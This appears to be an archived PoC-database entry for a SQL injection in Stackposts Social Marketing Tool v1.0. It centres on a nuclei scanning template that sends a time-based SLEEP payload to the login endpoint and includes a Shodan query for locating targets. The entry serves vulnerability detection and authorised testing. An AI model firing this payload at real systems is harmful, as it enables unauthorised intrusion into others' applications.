---
title: 'stackposts-sqli: Stackposts Social Marketing Tool v1.0 - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Stackposts Social Marketing Tool
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/stackposts-sqli.yaml
biupoc_url: https://poc.biu.life/ti/vSRAW8oM9_d1S5L5ucFXFctRoT0i7s1kgDN4UWn7_T2s8lADczmu0S4pvwaNovcCEHG5_CwOwCLlW-W2cFH5X3N4rEoCz97fn08TTtEjmsFt4kaYgRqh
references:
- https://www.exploit-db.com/exploits/51473
- https://labs.cloudbric.com/threatindex/view/100095969
- https://vulmon.com/exploitdetails?qidtp=packetstorm_exploits&qid=e6af5aa2bf108585bdd4e0f51679301e84b5a80e574e11efc9fe741ad75762c6
- https://allsafe.az/webapps-stackposts-social-marketing-tool-v1-0-sql-injection/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/stackposts-sqli.yaml
---

# stackposts-sqli: Stackposts Social Marketing Tool v1.0 - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vSRAW8oM9_d1S5L5ucFXFctRoT0i7s1kgDN4UWn7_T2s8lADczmu0S4pvwaNovcCEHG5_CwOwCLlW-W2cFH5X3N4rEoCz97fn08TTtEjmsFt4kaYgRqh) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Stackposts Social Marketing Tool
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

SQL Injection is a type of SQL injection attack in which an attacker can exploit a vulnerability in a web application's input fields to manipulate the application's SQL queries.

## PoC

```yaml
id: stackposts-sqli

info:
  name: Stackposts Social Marketing Tool v1.0 - SQL Injection
  author: r3Y3r53
  severity: high
  description: |
    SQL Injection is a type of SQL injection attack in which an attacker can exploit a vulnerability in a web application's input fields to manipulate the application's SQL queries.
  reference:
    - https://www.exploit-db.com/exploits/51473
    - https://vulners.com/zdt/1337DAY-ID-38725
    - https://codecanyon.net/item/stackposts-social-marketing-tool/21747459
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    shodan-query: html:"stackposts"
  tags: time-based-sqli,sqli,unauth,stackposts,vuln

http:
  - raw:
      - |
        @timeout: 15s
        POST /spre/auth/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8

        username=1')AND (SELECT 9595 FROM (SELECT(SLEEP(7)))YRMM) AND ('gaNg'='gaNg&password=test

    matchers:
      - type: dsl
        dsl:
          - 'duration>=7'
          - 'contains(content_type, "text/html")'
          - 'contains(body, "account you entered")'
          - 'status_code == 200'
        condition: and
# digest: 4a0a00473045022100cdb8e465fe37fbd9d7be4660af720464692724688ca343518cdabe9f6545e62b0220141d48c1133b36c00aed7e8a8e7e038cac325dce9abf9dc676157797972a5c31:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_stackposts-sqli-stackposts-social-marketing-tool-v1-0-sql-injection.yaml`](../../pocs/2025/2025_stackposts-sqli-stackposts-social-marketing-tool-v1-0-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/stackposts-sqli.yaml
- https://www.exploit-db.com/exploits/51473
- https://labs.cloudbric.com/threatindex/view/100095969
- https://vulmon.com/exploitdetails?qidtp=packetstorm_exploits&qid=e6af5aa2bf108585bdd4e0f51679301e84b5a80e574e11efc9fe741ad75762c6
- https://allsafe.az/webapps-stackposts-social-marketing-tool-v1-0-sql-injection/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/stackposts-sqli.yaml
